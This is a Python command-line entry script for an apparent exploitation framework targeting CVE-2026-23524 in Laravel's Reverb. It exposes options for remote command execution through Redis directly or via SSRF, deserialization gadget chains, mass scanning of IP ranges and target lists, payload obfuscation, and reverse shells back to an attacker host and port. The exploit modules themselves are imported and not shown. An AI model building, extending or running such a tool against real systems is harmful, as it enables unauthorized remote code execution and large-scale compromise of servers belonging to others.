#!/usr/bin/env python3

import argparse
import warnings
import sys
warnings.filterwarnings("ignore")

from core.scanner import ReverbExploitScanner
from core.exploit_engine import ExploitEngine
from exploit.redis_direct import RedisDirectExploit
from exploit.redis_ssrf import RedisSsrfExploit
from shell.reverse_shell import ReverseShellGenerator

def main():
    parser = argparse.ArgumentParser(description="Reverb CVE-2026-23524 Exploitation Framework")
    parser.add_argument("-u", "--url", help="Target URL")
    parser.add_argument("-t", "--target", help="Target IP/hostname")
    parser.add_argument("-p", "--port", help="Target port (default: 8080)", default=8080, type=int)
    parser.add_argument("--redis-host", help="Redis host for direct attack")
    parser.add_argument("--redis-port", help="Redis port (default: 6379)", default=6379, type=int)
    parser.add_argument("--redis-pass", help="Redis password if required")
    parser.add_argument("-c", "--command", help="Command to execute", default="id")
    parser.add_argument("--chain", help="Gadget chain (rce1, rce6, etc)", default="rce1")
    parser.add_argument("--laravel-version", help="Laravel version (10, 11, 12)", default="11")
    parser.add_argument("-H", "--headers", help="Headers to add to request", action="append")
    parser.add_argument("-P", "--proxy", help="Proxy URL for requests")
    parser.add_argument("-d", "--debug", help="Enable debug output", action="store_true")
    parser.add_argument("-v", "--verbose", help="Verbose output", action="store_true")
    parser.add_argument("-S", "--scan", help="Scan mode", action="store_true")
    parser.add_argument("-r", "--range", help="CIDR range for scanning")
    parser.add_argument("-f", "--file", help="File containing list of targets (one per line)")
    parser.add_argument("-T", "--threads", help="Number of threads (default: 10)", default=10, type=int)
    parser.add_argument("-o", "--output", help="Output file for results")
    parser.add_argument("--ssrf-url", help="SSRF vulnerable URL for exploitation")
    parser.add_argument("--channel", help="Redis channel (default: auto-detect)")
    parser.add_argument("--lhost", help="Attacker IP for reverse shell")
    parser.add_argument("--lport", help="Attacker port for reverse shell", type=int)
    parser.add_argument("--shell-type", help="Reverse shell type (bash, nc, python, php)", default="bash")
    parser.add_argument("--payload-file", help="Load payload from file")
    parser.add_argument("--save-payload", help="Save generated payload to file")
    parser.add_argument("--obfuscate", help="Obfuscate payload", action="store_true")

    args = parser.parse_args()

    # Scan mode
    if args.scan or args.range or args.file:
        scanner = ReverbExploitScanner(verbose=args.verbose, debug=args.debug)
        scanner.run(args)
    # SSRF mode
    elif args.ssrf_url:
        exploit = RedisSsrfExploit(verbose=args.verbose, debug=args.debug)
        exploit.run(args)
    # Direct Redis mode
    elif args.redis_host:
        exploit = RedisDirectExploit(verbose=args.verbose, debug=args.debug)
        exploit.run(args)
    # Reverse shell generator
    elif args.lhost and args.lport:
        generator = ReverseShellGenerator(verbose=args.verbose)
        generator.run(args)
    # Single target scan + exploit
    elif args.target or args.url:
        engine = ExploitEngine(verbose=args.verbose, debug=args.debug)
        engine.run(args)
    else:
        parser.print_help()
        sys.exit(1)

if __name__ == "__main__":
    main()
